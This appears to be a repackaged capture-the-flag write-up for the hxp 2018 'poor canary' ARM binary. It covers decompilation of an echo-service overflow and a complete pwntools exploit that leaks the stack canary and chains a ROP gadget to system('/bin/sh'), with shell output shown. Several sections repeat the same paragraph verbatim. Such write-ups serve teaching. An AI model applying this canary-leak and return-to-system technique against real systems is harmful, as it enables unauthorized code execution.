# Hxp 2018 poor canary

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F75EBE4F3EC9B18B`
> Repository: guyinatuxedo/nightmare
> Original path: modules/14-ret_2_system/hxp18_poorCanary/readme.md
> Source: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/14-ret_2_system/hxp18_poorCanary/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

When we take a look at the main function in Ghidra, we see this: So we can see here that it starts off by printing the string "Welcome to hxp\'s Echo Service!". Proceeding that it enters into a while (true) loop. Each iteration of the loop scans in 0x60 bytes worth of data into input + 1, which can only hold 40 bytes. So we have a buffer overflow. In addition to that it will print our input using puts(input + 1).

## Concept

When we take a look at the main function in Ghidra, we see this: So we can see here that it starts off by printing the string "Welcome to hxp\'s Echo Service!". Proceeding that it enters into a while (true) loop. Each iteration of the loop scans in 0x60 bytes worth of data into input + 1, which can only hold 40 bytes. So we have a buffer overflow. In addition to that it will print our input using puts(input + 1).

## Objective

Reproduce the documented solution for Hxp 2018 poor canary and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reversing
- Ret2System
- Ret2System (command 2)
- Ret2System (command 3)

## Tools

python, pwntools, gdb, checksec, objdump, file, ghidra

## Phases

### analysis: Reversing

When we take a look at the main function in Ghidra, we see this: So we can see here that it starts off by printing the string "Welcome to hxp\'s Echo Service!". Proceeding that it enters into a while (true) loop. Each iteration of the loop scans in 0x60 bytes worth of data into input + 1, which can only hold 40 bytes. So we have a buffer overflow. In addition to that it will print our input using puts(input + 1).

Documented artifact:
undefined4 main(void)

{
  ssize_t bytesRead;
  char input [41];
  int stackCanary;
  int canary;
 
  canary = __stack_chk_guard;
  setbuf((FILE *)stdout,(char *)0x0);
  setbuf((FILE *)stdin,(char *)0x0);
  puts("Welcome to hxp\'s Echo Service!");
  while( true ) {
    printf("> ");
    bytesRead = read(0,input + 1,0x60);
    if ((bytesRead < 1) || ((input[bytesRead] == '\n' && (input[bytesRead] = '\0', bytesRead == 1)))
       ) break;
    puts(input + 1);
  }
  if (canary == __stack_chk_guard) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

**Expected:** we see this: So we can see here that it starts off by printing the string "Welcome to hxp\'s Echo Service!".

### analysis: Ret2System

So with that we will be able to overwrite the return address and get code execution. The only question is what will we execute with it. We can see that system is imported into the binary at 0x16d90, so that is a good candidate: We can also see it using objdump: Next we just need to prep the argument for the system function. In Ghidra we can see that the string /bin/sh is at 0x71eb0: The next thing that we will need is a ROP gadget that will pop values into the r0 and pc registers. The code will

Documented artifact:
**************************************************************
                             *                          FUNCTION                          *
                             **************************************************************
                             int __stdcall system(char * __command)
             int               r0:4           
             char *            r0:4           __command
                             __libc_system                                   XREF[1]:     Entry Point(*)  
                             system
        00016d90 00 00 50 e3     cmp        __command,#0x0

**Expected:** return address and get code execution.

### analysis: Ret2System (command 2)

So with that we will be able to overwrite the return address and get code execution. The only question is what will we execute with it. We can see that system is imported into the binary at 0x16d90, so that is a good candidate: We can also see it using objdump: Next we just need to prep the argument for the system function. In Ghidra we can see that the string /bin/sh is at 0x71eb0: The next thing that we will need is a ROP gadget that will pop values into the r0 and pc registers. The code will

Documented artifact:
$    arm-none-eabi-objdump -D canary | grep libc_system
00016d90 :
   16d94:    0a000000     beq    16d9c

**Expected:** return address and get code execution.

### analysis: Ret2System (command 3)

So with that we will be able to overwrite the return address and get code execution. The only question is what will we execute with it. We can see that system is imported into the binary at 0x16d90, so that is a good candidate: We can also see it using objdump: Next we just need to prep the argument for the system function. In Ghidra we can see that the string /bin/sh is at 0x71eb0: The next thing that we will need is a ROP gadget that will pop values into the r0 and pc registers. The code will

Documented artifact:
s_/bin/sh_00071eb0                              XREF[1]:     do_system:00016d58(*)  
        00071eb0 2f 62 69        ds         "/bin/sh"
                 6e 2f 73
                 68 00

**Expected:** return address and get code execution.

### exploitation: Exploit

Putting it all together we have the following exploit: When we run it: Just like that, we popped a shell!

```text
# This exploit is based off of: https://ctftime.org/writeup/12568

from pwn import *

target = process(['qemu-arm', 'canary'])

system = p32(0x16d90)
binsh = p32(0x71eb0)

# pop {r0, r4, pc}
gadget = p32(0x26b7c)

def clearInput():
    print target.recvuntil('>')

def leakCanary():
    target.send("0"*41)
    print target.recvuntil('0'*41)
    leak = target.recv(3)
    canary = u32("\x00" + leak)
    print "Stack canary: " + hex(canary)
    return canary
clearInput()

canary = leakCanary()

payload = ""
payload += "0"*40
payload += p32(canary)
payload += "1"*12
payload += gadget
payload += binsh
payload += "2"*4
payload += system

target.sendline(payload)
target.sendline("")

target.interactive()
```

### exploitation: Exploit (command 2)

Putting it all together we have the following exploit: When we run it: Just like that, we popped a shell!

```bash
python exploit.py
[+] Starting local process '/usr/bin/qemu-arm': pid 20280
Welcome to hxp's Echo Service!
>
 00000000000000000000000000000000000000000
Stack canary: 0x2c7cd100
[*] Switching to interactive mode

0000000000000000000000000000000000000000
$ w
 16:35:30 up  4:17,  1 user,  load average: 1.09, 1.18, 1.13
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
guyinatu :0       :0               12:19   ?xdm?  26:12   0.01s /usr/lib/gdm3/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu gnome-session --session=ubuntu
ls
canary    exploit.py  readme.md  ROPgadget.py
```

## Source

- Repository: `guyinatuxedo/nightmare`
- Path: `modules/14-ret_2_system/hxp18_poorCanary/readme.md`
- Commit: `c1d643aeade6893944fea413694dbd46f56fa197`
- URL: https://github.com/guyinatuxedo/nightmare/blob/c1d643aeade6893944fea413694dbd46f56fa197/modules/14-ret_2_system/hxp18_poorCanary/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
